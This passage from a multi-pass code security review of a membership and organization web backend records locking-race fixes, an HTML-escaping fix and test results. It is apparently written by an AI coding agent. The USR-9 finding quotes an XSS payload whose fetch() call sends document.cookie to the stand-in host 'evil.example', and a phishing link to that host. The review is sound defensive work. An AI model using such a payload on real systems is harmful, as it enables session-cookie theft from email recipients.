  guard, mirroring exactly how ELEC-06 pass 6 validated its own new test.

**Re-verified, not re-derived — all three open findings unchanged:**

- **USR-5** (LOW/MED, unbounded lists) — `get_archived_members`
  (`member_status.py:751`), `list_users_with_roles` (`users.py:700`),
  `leave_widget_summary` (`member_leaves.py:52`), and
  `MemberLeaveService.list_leaves` (`member_leave_service.py:160`) all still
  read the full table with no pagination. Line numbers checked against the
  current (post-pass-5) file state; `member_status.py`'s citation is
  unchanged from pass 5 (its 25-line diff landed above this function, not
  inside it). Still open, still mirrored in `KNOWN_LIMITATIONS.md`.
- **USR-8** (MED, over-broad `GET /users` field set) — `UserService.get_
users_for_organization` (`user_service.py:24`), `UserListResponse`
  (`schemas/user.py:349` — shifted from pass 3's original 271-298 citation by
  ordinary file growth across three intervening passes, not a regression;
  `schemas/user.py` is byte-identical to pass 5), and `list_users`
  (`users.py:102`) unchanged. Still open, still mirrored.
- **USR-10a** (LOW, `_tier_member_counts` not a locking read against
  `MembershipTierService.advance_all`) — `member_status.py:1031` (helper) and
  `:1068` (`update_membership_tier_config`), both within this pass's
  independently-re-verified `member_status.py` diff region; the
  Organization-row lock USR-10 added, and the deliberate choice not to
  extend it into a member-row lock (deadlock-avoidance argument), both
  re-read and confirmed unchanged. Still flagged, still mirrored.

**0 application-code defects found. 1 regression test added** (closing a
previously-unverified, already-correct org-scoping gap in the MCP location
tools — the same class of finding, and the same "verify the negative before
counting it" discipline, as ELEC-06 pass 6's `test_elections_are_org_scoped`).

## Completion gate (pass 6)

| Check                                                                                                                                                                                                                                                                                 | Result                                                                                                                                 |
| ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | -------------------------------------------------------------------------------------------------------------------------------------- |
| `flake8 app/ tests/ alembic/`                                                                                                                                                                                                                                                         | ✅ 0 violations                                                                                                                        |
| `black --check app/ tests/ alembic/`                                                                                                                                                                                                                                                  | ✅ clean (1596 files unchanged)                                                                                                        |
| `isort --check-only app/ tests/ alembic/`                                                                                                                                                                                                                                             | ✅ clean                                                                                                                               |
| `validate_migrations.py --strict`                                                                                                                                                                                                                                                     | ✅ 444 revisions, single head `6ab7d903fae5` — unchanged (no migration this pass)                                                      |
| `check_route_permissions.py --strict`                                                                                                                                                                                                                                                 | ✅ 228 routes, 0 errors, 0 warnings                                                                                                    |
| `pytest tests/ -k "member_status or member_leave or property_return or user_list or platoon or users or organization or rank_grant or role_edit or audit_history or ceiling or administrative or membership_tier or capacity_locking or navigation_layout or setup_checklist or mcp"` | ✅ 840 passed, 1 pre-existing skip (`py_vapid`), 0 failed                                                                              |
| `pytest tests/ -m "not integration and not slow and not docker"` (full unit suite — run broadly since this pass touched the shared `test_mcp_tools.py`)                                                                                                                               | ✅ 10,199 passed, 1 pre-existing skip, 0 failed (unchanged from pass 5's own count)                                                    |
| `cd frontend && npm run typecheck`                                                                                                                                                                                                                                                    | ✅ 0 errors                                                                                                                            |
| `cd frontend && npm run lint`                                                                                                                                                                                                                                                         | ✅ 0 errors, 0 warnings (no frontend file in this feature's domain changed since pass 5; run anyway per the completion-gate checklist) |

The new `test_locations_are_org_scoped` guard test was confirmed to fail
against deliberately reintroduced unscoped code (a second org's principal
seeing the first org's location; `assert 1 == 0`) before being counted as
covering the gap, and restored/re-run clean afterward.

---

## Pass 5 (2026-09-14)

**Scope:** full domain since pass 4's merge commit `83a55e014` (PR #2402):
`endpoints/users.py`, `endpoints/organizations.py`, `endpoints/member_status.py`,
`endpoints/member_leaves.py`, `services/user_service.py`,
`services/organization_service.py`, `services/member_leave_service.py`,
`models/user.py`, `schemas/user.py`, `schemas/organization.py`.

**Diff-driven, confirmed by `git diff 83a55e014..origin/main -- <file>`:**
`users.py`, `member_leaves.py`, `services/user_service.py`,
`services/organization_service.py`, `services/member_leave_service.py`, and
`models/user.py` are **byte-identical** to pass 4's own review — zero diff
across five days of unrelated commits landing elsewhere in the tree.
`organizations.py` (+136/-3) and `member_status.py` (+169/-24) changed, both
from unrelated feature work (`f14370f4a` department-wide navigation-layout
setting, `1e939465b`/`cd0fab900`/`55270e94c`/`1c0355ddf` membership-tier
config validation, `ac9990d0c` email-config fixes touching the setup
checklist's inventory-category split). `schemas/organization.py` changed
(+103/-3) for the same two features (`AppearanceSettings`,
`MembershipTierSettings`/`MembershipTierBenefits` validation).

**Read in full:** `organizations.py` (all 1,627 lines, all 21 routes — up one
from pass 4's 20) and `member_status.py` (all 1,247 lines, all 12 routes,
unchanged count) end to end, not diff-only, given this is the core
identity/tenancy surface. `schemas/organization.py`'s full diff. The new
`PATCH /settings/appearance` route and `AppearanceSettings` schema; the
`get_setup_checklist`/`update_membership_tier_config`/
`get_membership_tier_config` diffs in full, including every new helper
(`_tier_member_counts`, the duplicate-id/ordering/occupied-tier validation in
`update_membership_tier_config`).

**Re-enumerated, not re-derived:** `users.py`'s 16 by-id (`{user_id}`) routes
re-checked by the same mechanical extraction pass 4 used (parse each route
function, assert `organization_id` appears in its body) — all 16 still carry
it, consistent with the file being byte-identical. `member_leaves.py`'s 7
routes read in full: every leave lookup passes
`organization_id=str(current_user.organization_id)` into the service layer,
`get_member_leaves` still self-or-admin gates. `organizations.py`'s 21 routes
confirmed to still carry **no by-id path parameter** — every route (including
the new `/settings/appearance` and the pre-existing but previously
uncounted-by-route `/retention-policy` pair) resolves exclusively off
`current_user.organization_id`; XC-3 does not apply to this file by
construction, re-confirmed by direct read rather than inferred.
`/retention-policy`'s `record_class` path parameter is validated against a
fixed `RECORD_CLASSES` allowlist in `retention_service.py` (raises
`ValueError` → 400 for an unknown class) and its JSON-column write uses
`copy.deepcopy()` (Pitfall #12) — read in full since it shares this file's
by-id-free design and hadn't been individually named in a prior pass's route
count.

## Findings (pass 5)

### USR-10 — MED — `change_membership_type` and `update_membership_tier_config` raced each other with no lock, letting a member be assigned to a tier the other request was mid-way through deleting (or vice versa) — ✅ FIXED

**What:** `PATCH /users/{user_id}/membership-type` (`change_membership_type`)
validates the caller's chosen tier against the org's stored `membership_tiers`
ladder before writing `User.membership_type`. `PUT
/users/membership-tiers/config` (`update_membership_tier_config`) — new this
pass, replacing pass-3-and-earlier's two-field ad-hoc validation with full
`MembershipTierSettings` model validation, duplicate-id detection, and a
"cannot remove or rename a tier that members hold" occupancy check
(`_tier_member_counts`) — decides whether a tier is safe to delete by
counting who currently holds it. Neither locked the `Organization` row before
reading `settings.membership_tiers`, so two requests arriving together could
pass each other: `update_membership_tier_config` counts zero members on tier
"probationary" and removes it, while a concurrent `change_membership_type`
validates "probationary" against the ladder it read before the removal
committed and writes a member onto it — landing a row whose
`membership_type` matches no tier in the stored config. Per this pass's own
new code comments (`_tier_member_counts`'s docstring, quoting the concern
directly), that id is not something `split_membership_type` guesses at: the
member silently falls out of the operational body and the ballot electorate,
with nothing reporting it. The reverse interleaving (remove races ahead of an
in-flight assignment to the same tier) has the identical result.

**Where:** `backend/app/api/v1/endpoints/member_status.py:857-863`
(`change_membership_type`'s tier-ladder read) and `:1068-1084`
(`update_membership_tier_config`'s organization read).

**Failure scenario:** two officers holding `members.manage` — plausible in
any department where more than one person edits settings, e.g. a secretary
and a training officer both in the admin screens during a bylaws update
session — one renaming/removing a tier while the other processes a routine
membership-type change for a different member, landing on exactly this
interleaving. Neither request errors; both return success; the resulting row
is silently inconsistent.

**Impact:** MED. `members.manage`-gated on both sides (not reachable by an
ordinary member), org-scoped (not cross-tenant), and requires two
administrative actions to overlap — narrower than a capacity leak an
unauthenticated or low-privilege caller could trigger at will. Raised to MED
rather than LOW because the failure is silent (no error, no audit trail
distinguishing it from a normal successful change) and the consequence
(a member falling out of the electorate) is exactly the class of defect
CLAUDE.md Pitfall #27 and this rotation's checklist exist to catch before a
department discovers it at the next election.

**Fix:** both handlers now lock the `Organization` row (`.with_for_update()`)
before reading `settings.membership_tiers` — `change_membership_type`
already locked its target `User` row for pass 2's rank/class invariant, and
now also locks the org row after it, before validating the requested tier;
`update_membership_tier_config` locks the org row as its very first
statement, before `_tier_member_counts`. This is deliberately **not**
extended to make `_tier_member_counts` itself a locking read (see USR-10a
below, flagged rather than fixed) — analyzed and rejected: `_tier_member_counts`
would need per-member `FOR UPDATE` locks across the whole roster to be
current per Pitfall #27's "the count itself must be a locking read" half,
and `MembershipTierService.advance_all` (a separate, unattended batch job
already carrying its own carefully-tuned per-member locking from pass 2's
different race) acquires member-row locks one at a time across its own scan
without ever locking the Organization row. Locking both the Organization row
_and_ arbitrary member rows in `update_membership_tier_config` while
`advance_all` locks member rows without ever touching the Organization row
opens a textbook AB/BA deadlock: one transaction holding a member row and
waiting on the Organization row, the other holding the Organization row and
waiting on that same member row. The fix implemented here avoids that
entirely — `update_membership_tier_config` locks **only** the Organization
row, never an individual member row, so it can never be the second half of
that cycle — and closes the primary, directly-reachable race between the two
declared-scope endpoints. `change_membership_type`'s existing member-row lock
is taken _before_ its (new) Organization lock, which is safe specifically
because `update_membership_tier_config` never contends for a member row at
all; a source-inspection test asserts that invariant holds, not just that a
lock is present, so a future change that adds a member-row lock to
`update_membership_tier_config` fails loudly rather than quietly
reintroducing the cycle.

Guarded by three tests added to `tests/test_capacity_locking.py`
(`TestMembershipTierEligibility`, this codebase's established repo-wide
sweep for exactly this invariant — CLAUDE.md names it directly as enforcing
"both halves at every site"): `test_change_membership_type_locks_the_organization_row`
(asserts **two** `with_for_update()` calls, not merely one — a bare
presence check would have passed vacuously against the pre-existing User
lock from pass 2, which is a different lock protecting a different race, so
the test counts rather than merely detects), `test_update_membership_tier_config_locks_the_organization_row`,
and `test_the_organization_lock_is_taken_before_the_member_lock` (asserts the
lock ordering itself, and that `update_membership_tier_config` never takes a
member-row lock at all — the deadlock-avoidance argument above, checked by
source rather than merely asserted in a comment). The first two confirmed to
fail against the pre-fix code via `git stash` (1 lock found where 2 were
required; no lock found at all), reproducing exactly the gap this finding
describes; the ordering test does not distinguish pre-fix from post-fix code
by itself (it holds either way, since the pre-existing member-row lock was
never reordered) and is not counted as regression evidence for USR-10 on its
own — it is a structural guard against a _future_ regression, the same
non-discriminating-test caveat pass 3's own USR-7 write-up flagged for a
different test.

### USR-10a — LOW — `_tier_member_counts` is not a locking read, so `update_membership_tier_config`'s occupancy check can still miss a `MembershipTierService.advance_all` write that commits between this transaction's snapshot and its lock acquisition — ✅ FIXED 2026-10-11

> **Resolved 2026-10-11 (owner decision: option (a)).** `advance_all` locks the
> `Organization` row first and holds it for the whole scan;
> `change_membership_type` now takes the `Organization` lock before its member
> lock, so every tier writer locks in one order; and
> `update_membership_tier_config` ends its read-only transaction before taking
> the lock, so its plain occupancy count is answered from a snapshot taken
> after the lock — without that last step the lock alone does not close the
> race (the edit's snapshot predates it). `tests/test_membership_tier_lock_race.py`
> drives the scan against the edit on real connections; both tests fail with
> the snapshot step removed. The analysis below is the original flag.

**What:** the fix above closes the race between the two `member_status.py`
endpoints. It does not close every direction of Pitfall #27's "the count
itself must be a locking read" requirement against a _third_ writer:
`MembershipTierService.advance_all` (`services/membership_tier_service.py`,
not in this feature's declared scope) writes `User.membership_type` during
its unattended monthly/on-demand scan without ever locking the `Organization`
row. `update_membership_tier_config`'s occupancy count
(`_tier_member_counts`) is a plain `SELECT`, so under InnoDB's default
REPEATABLE READ it answers from the snapshot fixed at this transaction's
first read (the auth dependency's own `User` lookup, before the handler even
runs) — a snapshot that predates the Organization lock this pass added.
If an `advance_all` run commits a member onto the tier being removed in the
narrow window between that snapshot and this request's lock acquisition
(only possible when `advance_all` is not itself blocked waiting on the
Organization lock, i.e. it was never contending for it in the first place),
the occupancy check can still miss it.

**Why not fixed here:** the only complete fix is making the `advance_all`
member-row locks and `update_membership_tier_config`'s occupancy check
share one consistent lock order, which means either (a) giving `advance_all`
an Organization-row lock for its entire scan duration — a real, if bounded,
availability cost (every settings edit in the org blocks for the scan's
duration) to a file `membership_tier_service.py` that was last tuned in pass
2 for an unrelated invariant, or (b) making `_tier_member_counts` a locking
read scoped only to the tiers actually being removed, which narrows but does
not structurally eliminate the same AB/BA risk documented in USR-10's fix
(`advance_all` locks member rows one at a time across its own loop without
ever locking Organization, so a broader Organization-then-member lock order
in this file and a member-only order in that one are not consistently
nested). Either is a change to that service's own, separately-tuned locking
scheme and a deliberate availability/correctness tradeoff — architectural
discussion beyond a scoped fix, per this rotation's own escalation rule, not
a defect this pass silently walked past.

**Impact:** LOW. Requires three conditions simultaneously: an org running
the unattended tier-advancement scan, an admin editing tier config at the
same moment, and a specific narrow commit-ordering window that (unlike
USR-10) is _not_ closed merely by two requests contending for the same lock
— `advance_all` must simply never have asked for the Organization lock at
all during the relevant window. `members.manage`-gated indirectly (the scan
itself runs unattended, but its trigger and the config edit both require
that permission), org-scoped, self-healing on the next `advance_all` run in
the common case (a member whose type drifts to an unrecognized id is
`off_ladder`-counted and skipped by future scans, not silently re-corrupted
further). Mirrored into `docs/KNOWN_LIMITATIONS.md`.

## Verified good ✅ (re-confirmed pass 5)

- **`users.py` and `member_leaves.py` byte-identical to pass 4's review.**
  All 16 `users.py` by-id routes re-confirmed to filter `organization_id`
  (mechanical extraction, not sampling); privilege-ceiling call sites
  (`_enforce_role_grant_ceiling`, `_enforce_rank_grant_ceiling`,
  `_enforce_account_reset_ceiling`, `assert_positions_retain_administrator`)
  re-confirmed present at their documented lines. `member_leaves.py`'s
  create-path FK validation (XC-1, `MemberLeaveService.create_leave`) and
  `get_member_leaves`'s self-or-admin gate re-confirmed by direct read.
- **USR-9 (pass 4's HTML-escaping fix) re-confirmed byte-for-byte intact** —
  `_send_property_return_email`'s fallback loop still escapes every context
  value except `items_list_html`, still passes the `re.sub` replacement as a
  closure rather than a raw string.
- **`organizations.py`'s 21 routes (up one) still carry no by-id path
  parameter** — read every handler individually rather than inferred; the
  new `/settings/appearance` route follows the same
  `current_user.organization_id`-only pattern as every sibling `/settings/*`
  PATCH, gated on the same `settings.manage`/`organization.update_settings`
  pair, with the same secret-free response shape (navigation layout carries
  no PII, matching the route's own docstring reasoning).
- **New `get_setup_checklist` additions (medical-supplies and storefront
  catalog counts) are org-scoped** — both new `func.count()` queries filter
  `organization_id == org_id`, matching every existing counter in the same
  function; the `StoreProduct` query is wrapped in the same
  try/except-and-log pattern as its neighbors, so a missing/unmigrated table
  degrades the checklist item rather than 500ing the whole endpoint.
- **`MembershipTierSettings`/`MembershipTierBenefits`/`MembershipTier` are
  fully bounded** — `tiers` capped at `max_length=50`
  (server-enforced, not merely documented), every benefit field has an
  explicit range (`voting_min_attendance_pct` 0–100,
  `voting_attendance_period_months` 1–60), `id`/`name` have length floors and
  ceilings. `update_membership_tier_config`'s duplicate-id check, the
  sort-order/years-required monotonicity check (prevents a reordered ladder
  from silently _demoting_ a long-serving member on the next `advance_all`
  run), and the occupied-tier removal refusal were each read against their
  own reasoning comments and found to match the stated intent.
- **`EmailServiceSettings.use_tls` is no longer a dead switch** — the new
  `_derive_use_tls` model validator computes it from the same
  `resolve_smtp_settings` the actual sender consults, closing a genuine
  Pitfall #19 instance (stored, returned in the API response, read by
  nothing) rather than introducing a second, potentially-disagreeing
  authority.
- **`/retention-policy` GET/PUT (pre-existing, individually verified this
  pass)**: `record_class` validated against `RECORD_CLASSES`, no
  cross-tenant surface (org resolved via `db.get(Organization,
str(current_user.organization_id))`, no client-supplied org id anywhere),
  JSON mutation uses `copy.deepcopy()`.
- **No new `.ilike()`/`.like()`, raw `csv.writer`, or
  `window.confirm`/`alert`/`prompt`** in any of the four backend files
  (grepped fresh this pass — 0 hits).
- **USR-5 (unbounded lists) and USR-8 (over-broad `GET /users` field set)
  re-verified still open/flagged, current line numbers checked against this
  pass's file state** — `get_archived_members` now at `member_status.py:751`
  (was 738–747; the file grew from this pass's own additions, not a
  regression), `get_users_for_organization`/`UserListResponse` unchanged
  (file byte-identical to pass 4). `docs/KNOWN_LIMITATIONS.md` entries for
  both re-read and confirmed still accurate.

## Completion gate (pass 5)

| Check                                                                                                                                                                                                                                                                          | Result                                                                                                                                                     |
| ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ | ---------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `flake8` on both changed files (`member_status.py`, `tests/test_capacity_locking.py`)                                                                                                                                                                                          | ✅ 0 violations                                                                                                                                            |
| `black --check` on both changed files                                                                                                                                                                                                                                          | ✅ clean                                                                                                                                                   |
| `isort --check-only` on both changed files                                                                                                                                                                                                                                     | ✅ clean                                                                                                                                                   |
| `validate_migrations.py --strict`                                                                                                                                                                                                                                              | ✅ 444 revisions, single head — unchanged (no migration this pass)                                                                                         |
| `pytest tests/ -k "member_status or member_leave or property_return or user_list or platoon or users or organization or rank_grant or role_edit or audit_history or ceiling or administrative or membership_tier or capacity_locking or navigation_layout or setup_checklist"` | ✅ 564 passed, 1 pre-existing skip (`py_vapid`), 0 failed                                                                                                  |
| `pytest tests/` (full backend suite)                                                                                                                                                                                                                                           | ✅ 12559 passed, 21 skipped (pre-existing/environmental: Docker daemon/registry unavailable, `py_vapid` optional dep, opt-in API-contract suite), 0 failed |
| Frontend `typecheck`/`lint`                                                                                                                                                                                                                                                    | not run — no frontend file touched this pass, per CLAUDE.md's "match the verification to the change"                                                       |

The USR-10 guard tests (`test_change_membership_type_locks_the_organization_row`,
`test_update_membership_tier_config_locks_the_organization_row`) were
confirmed to fail against the pre-fix code via `git stash` (1 lock found
where 2 were required; 0 locks found where 1 was required) before being
counted as covering the finding.

---

## Pass 4 (2026-09-08)

**Scope:** full domain since pass 3's merge commit `b267ee1` (PR #2280):
`endpoints/users.py`, `endpoints/organizations.py`, `endpoints/member_status.py`,
`endpoints/member_leaves.py`, `services/user_service.py`,
`services/organization_service.py`, `services/member_leave_service.py`,
`models/user.py`, `schemas/user.py`, `schemas/organization.py`, every
migration touching these tables since, and the in-app frontend surface — a
`git diff --stat` against `frontend/src/` since `b267ee1` (191 files, mostly
unrelated scheduling/mobile-accessibility work), narrowed to every hit on
user/organization/member terms.

**Read in full (diff-driven):** the six-site `users.py` defense-in-depth diff
(`1d580ea`, org-filtering re-reads that were already safe by construction —
not a finding, a hardening pass from a different, already-closed tenancy
burn-down; re-verified each of the six sites still carries the added
`organization_id` clause and the comment explaining why it is redundant); the
new `frontend/src/pages/members/admin/settings/` module (`MembersSettingsPage`,
`MembershipIdSection`, `ContactVisibilitySection`, `membersSettingsSections.ts`,
`MembersSettingsRedirect`) and its three backing routes in `organizations.py`
(`GET`/`PATCH /settings/membership-id`, `GET /settings/membership-id/preview`)
— new since a prior pass but present, unchanged, since before pass 3's merge
point (route-count reconciliation below); `OrganizationService.
generate_next_membership_id`'s row-locking counter (CLAUDE.md Pitfall #27 —
correctly locks the parent row `with_for_update()` before the uniqueness
scan, and deep-copies the JSON settings before mutating, Pitfall #12); the
`Members.tsx`/`MembersAdminHub.tsx` `members.create`→`users.create` permission
correction (a pre-existing frontend/backend permission-string mismatch that
sent officers holding `members.manage` but not `users.create` to a button
that would 403 — fixed by a prior, non-security-review change; re-verified
against the real gate on `POST /users` rather than taken on the commit
message's word); and, reading `member_status.py`'s lines 1-281 (pass 3
explicitly left unread — see its own scope note), the full lifecycle state
machine and the property-return-email fallback path, which is where this
pass's finding is.

**Re-enumerated, not re-derived:** all 65 routes across the four files (26 +
20 + 12 + 7 — up from pass 3's stated 62/61; reconciled below, not a
regression) — every route's auth dependency and permission string checked
against the route inventory below by mechanical AST-style extraction, not
sampling. Every by-id (`{user_id}`, `{leave_id}`) fetch in all four files
re-traced for an `organization_id` filter (XC-3), and the one client-supplied
FK on a create path (`member_leaves.py`'s `create_leave_of_absence` →
`MemberLeaveService.create_leave`) re-traced for its in-org check (XC-1). All
three new `organizations.py` membership-id routes checked individually:
`PATCH` is gated `require_permission("settings.edit",
"organization.update_settings")` — verified `settings.edit` is held only by
`president`/`it_manager` (wildcard) among the 27 seeded positions (`grep`
across `DEFAULT_POSITIONS`; no other position — including `secretary`,
`treasurer`, `membership_coordinator`, `vice_president`,
`board_of_directors` — carries it), so this is not an over-broad grant
relative to its sibling `/settings/*` PATCH routes. Both `GET` routes are
bare-auth, org-scoped exclusively by `current_user.organization_id` — the
same already-audited third category ORU-8b/pass-1's route inventory
documents for `/settings`, `/modules`, `/profile`, and the values they
return (an ID-format prefix/next-number preview) carry no PII or secret.

**Route-count reconciliation:** `users.py` 24→26 and `organizations.py`
19→20 against pass 3's stated totals, with **zero** line-level diff on either
file between pass 3's merge commit and the membership-id routes' introduction
— i.e., the code was already live at pass 3's review point and pass 3's own
count was short by two and one respectively, not a new addition slipping
through unreviewed. Confirmed by `git diff b267ee1..HEAD --stat` returning
empty for `organizations.py`/`schemas/organization.py` entirely, and only the
six-site defense-in-depth diff for `users.py`. Each of the newly-counted
routes was individually re-verified this pass regardless (membership-id ×3
above; the remaining users.py discrepancy is `get_deletion_impact`, already
covered under pass 1's "Verified good" ceiling/redaction sweep by file
but not previously named in a per-route count).

**Not re-read line-by-line:** `organization_service.py`'s non-module-settings,
non-membership-id methods — no diff signal since pass 3 pointed at either;
`schemas/organization.py` — zero diff since pass 3.

## Findings (pass 4)

### USR-9 — MED — The property-return-drop email's fallback template interpolated `reason`/`member_name`/`performed_by_name` into HTML with no escaping, and the same `re.sub` call would raise on a literal backslash-digit sequence in that text — ✅ FIXED

**What:** `_send_property_return_email` (`member_status.py`) sends the
formal "membership status changed to dropped" notice to the departed
member's own email address(es) and to every admin role in
`ADMIN_NOTIFY_ROLE_SLUGS` (CC), for every `dropped_voluntary`/
`dropped_involuntary` status change (`PATCH /users/{user_id}/status`,
`members.manage`-gated). When the organization has never opened the Email
Templates admin screen — `ensure_default_templates()` is only called from
`GET /email-templates`, so no `MEMBER_DROPPED` row exists in most
departments that haven't customized their notification wording — the
function falls back to `DEFAULT_MEMBER_DROPPED_HTML`/`_TEXT` and builds the
message itself with a raw `re.sub(pattern, str(val), rendered_html)` loop,
**bypassing** `EmailTemplateService.render()`/`_replace_variables()`, which
is the one place in this codebase that HTML-escapes template context values
(and is exactly what runs instead when a custom template _does_ exist — so
the two code paths for the same email disagreed on escaping). `reason` is
the officer's own free-text field on the status-change request; `member_name`
and `performed_by_name` are stored `full_name` values which are themselves
ordinary editable profile fields. None of the three were escaped before
being spliced into the HTML body.

A second defect in the same loop compounds it: `re.sub`'s replacement
argument, when passed as a plain string (not a callable), undergoes its own
backslash processing — `\1`, `\g<name>`, etc. A `reason` containing a literal
backslash-digit sequence (plausible in ordinary text — "returned 3 of 4
items\1 outstanding", a pasted file path, a stray OCR artifact) raises
`re.error: invalid group reference` **inside the try/except that is supposed
to make this function never fail the drop itself** — confirmed by the guard
test below, which reproduced `invalid group reference 1 at position 46`
against the pre-fix code. The exception is caught and logged, so the drop
still succeeds, but the notification email silently never sends — the same
"switch is stored, nothing consumes it" failure shape as CLAUDE.md Pitfall
#19, one layer down.

**Where:** `backend/app/api/v1/endpoints/member_status.py:247-265` (now
`:247-283` after the fix).

**Failure scenario:** an officer holding `members.manage` (a role held far
more broadly than `settings.manage` — every `membership_coordinator`,
`secretary`, `president`, and several others) drops a member with
`reason: "<img src=x onerror=fetch('https://evil.example/c?d='+document.cookie)>"`
or, more realistically for a phishing angle most email clients cannot
script-block, a `reason` with injected `<a href="https://evil.example">`
markup styled to look like a legitimate "dispute this notice" link. The
formatted HTML notice — carrying that markup unescaped — reaches the
departed member's inbox and every CC'd admin's inbox. Separately, and
without any malicious intent at all, an officer typing an ordinary reason
that happens to contain a backslash-digit sequence silently loses the
notification entirely, with no error surfaced anywhere the officer can see
(the exception is caught inside a `BackgroundTasks` callback and only
`logger.error`'d).

**Impact:** MED. Not a cross-tenant leak, and not reachable by more than a
`members.manage` holder — but it is a live HTML-injection path into an
outbound notification reaching multiple recipients, on the fallback path
most departments actually use (no template customization needed to trigger
it), and it silently drops the notification for a plausible class of benign
input. Checklist §4 ("User text in email HTML is `html.escape`d") names this
class directly.

**Fix:** the fallback loop now `html.escape()`s every context value before
substituting into `rendered_html` (except `items_list_html`, which is
already pre-escaped markup built by `build_items_list_html` — matching
`_RAW_HTML_VARIABLES`'s treatment of the same key in
`email_template_service.py`, so the two rendering paths agree on which
values are markup and which are text). `rendered_text` is **not** escaped —
matching `_replace_variables`'s own `escape_html=False` rule for the plain-
text alternative, since escaping there would corrupt an ordinary name like
"O'Brien" for no security benefit (nothing there is parsed as markup). Both
substitutions now pass the replacement as a closure (`lambda _m, v=val: v`)
rather than a raw string, so a value cannot be misread as a backreference —
this is what fixes the `re.error` crash, independent of the escaping
question. Guarded by
`tests/test_member_status_transitions.py::test_default_property_return_email_escapes_html_but_not_text`,
which drives the real fallback path (a `TemplateService.get_template`
stub returning `None`, matching the "no customized template" condition) with
a `reason` containing both an unescaped `<img onerror>` payload and a literal
`\1`, and asserts: the markup is escaped in `html_body`, present verbatim in
`text_body`, and the backslash sequence survives in both without raising —
confirmed to fail against the pre-fix code (`KeyError` because the exception
was swallowed before `send_email` was ever called, with the exact
`invalid group reference 1 at position 46` logged) via `git stash`, and to
pass after the fix.

## Verified good ✅ (re-confirmed pass 4)

- **All privilege-ceiling wiring re-confirmed at its documented call sites**,
  read directly rather than taken on pass 1-3's word:
  `_enforce_role_grant_ceiling` in `create_member` and both
  `assign_user_roles`/`add_role_to_user`; `_enforce_rank_grant_ceiling` in
  `create_member` and `update_user_profile`'s rank-change branch (including
  the locked, `populate_existing=True` read and the `member_class`/
  administrative-rank consistency checks pass 2 added); `assign_user_roles`'s
  `assert_positions_retain_administrator` last-admin guard on a full-replace
  role assignment; `admin_reset_password`/`admin_reset_mfa`'s self-block
  (`if str(user_id) == str(current_user.id): raise 400`) plus
  `_enforce_account_reset_ceiling`.
- **Self-or-admin gating re-confirmed by direct read on every bare-`get_
current_user` mutation**: `update_contact_info`, `update_user_profile`,
  `upload_photo`, `delete_photo`, `get_user_consents`, `get_member_leaves` —
  each checks `str(current_user.id) == str(user_id)` before falling back to
  a permission check, and each subsequent DB fetch is org-scoped.
- **Every by-id fetch across all four files still org-scopes**, including
  the six sites pass 3 flagged for pass 4 to watch (`assign_user_roles`,
  `add_role_to_user`, `remove_role_from_user`, `update_contact_info`,
  `update_user_profile`'s post-commit re-reads) — now carrying an explicit,
  redundant `organization_id` clause from the separate tenancy burn-down
  (`1d580ea`), read directly rather than inferred from the commit message.
- **The one client-supplied FK on a create path (XC-1) still validated**:
  `create_leave_of_absence`'s `user_id`, unchanged since pass 2/3
  (`member_leave_service.py:108-118`).
- **`organizations.py` still has no by-id path parameter across all 20
  routes** (up one from pass 3's 19, reconciled above) — every response
  still derives exclusively from `current_user.organization_id`.
- **New membership-ID counter is correctly locked and deep-copied.**
  `OrganizationService.generate_next_membership_id` locks the organization
  row (`with_for_update()`) before reading the counter, matching CLAUDE.md
  Pitfall #27 (two concurrent member creations cannot mint duplicate IDs),
  and uses `copy.deepcopy(org.settings or {})` before mutating the nested
  `membership_id` key, matching Pitfall #12.
- **Secrets stay redacted; USR-5 and USR-8 re-verified still open, current
  line numbers unchanged** (no diff on either file/region since pass 3) —
  not re-flagged with new text, mirrored forward as-is.
- **No new `.ilike()`/`.like()`, raw `csv.writer`, or `window.confirm`/
  `alert`/`prompt`** in any of the four backend files or the new frontend
  settings module (grepped fresh this pass).

## Completion gate (pass 4)

| Check                                                                                                                                                                                           | Result                                                                                                                                                     |
| ----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ---------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `flake8 app/ tests/ alembic/`                                                                                                                                                                   | ✅ 0 violations                                                                                                                                            |
| `black --check app/ tests/ alembic/`                                                                                                                                                            | ✅ clean (1536 files unchanged)                                                                                                                            |
| `isort --check-only app/ tests/ alembic/` (9.0.1, CI's pin)                                                                                                                                     | ✅ clean                                                                                                                                                   |
| `validate_migrations.py --strict`                                                                                                                                                               | ✅ 438 revisions, single head — unchanged (no migration needed)                                                                                            |
| `pytest tests/ -k "member_status or member_leave or property_return or user_list or platoon or users or organization or rank_grant or role_edit or audit_history or ceiling or administrative"` | ✅ 433 passed, 1 skipped (pre-existing `py_vapid`), 0 failed                                                                                               |
| `pytest tests/` (full backend suite)                                                                                                                                                            | ✅ 11851 passed, 21 skipped (pre-existing/environmental: Docker daemon/registry unavailable, `py_vapid` optional dep, opt-in API-contract suite), 0 failed |
| `tsc --noEmit` (`npm run typecheck`, aliased-compiler wrapper)                                                                                                                                  | ✅ 0 errors                                                                                                                                                |
| `eslint .` (`npm run lint`)                                                                                                                                                                     | ✅ 0 errors, 2 pre-existing warnings (unrelated `CallTypeChips.tsx`), well under the max-warnings-10 threshold — no frontend file modified this pass       |

`npm ci` was run at the worktree root before the first `npm run lint`
attempt, per this rotation's known worktree quirk — the first attempt showed
1116 warnings from unresolved TypeScript types (a stale `node_modules`
resolution), which vanished entirely after `npm ci`, confirming it was the
documented false-positive noise and not a regression.

The USR-9 guard test was confirmed to fail against the pre-fix code via
`git stash` before being counted as covering the finding (reproduced both
halves: the escaping gap, via a `KeyError` on `captured["html_body"]`
because the exception below it was swallowed, and the `re.sub` crash itself,
logged as `invalid group reference 1 at position 46`).

---

## Pass 3 (2026-09-02)

**Scope:** full domain since pass 2's merge commit `6823bece` (PR #1949):
`endpoints/users.py`, `endpoints/organizations.py`, `endpoints/member_status.py`,
`endpoints/member_leaves.py`, `services/user_service.py`,
`services/organization_service.py`, `services/member_leave_service.py`,
`models/user.py`, `schemas/user.py`, `schemas/organization.py`, every
migration touching these tables since, and the in-app frontend surface (no
dedicated module directory, same as pass 1/2) — `git diff --stat` against
`frontend/src/` since `6823bece`, reviewed file by file for every match on
user/organization/member terms.

**Read in full (diff-driven):** the `users.py`/`models/user.py` diff since
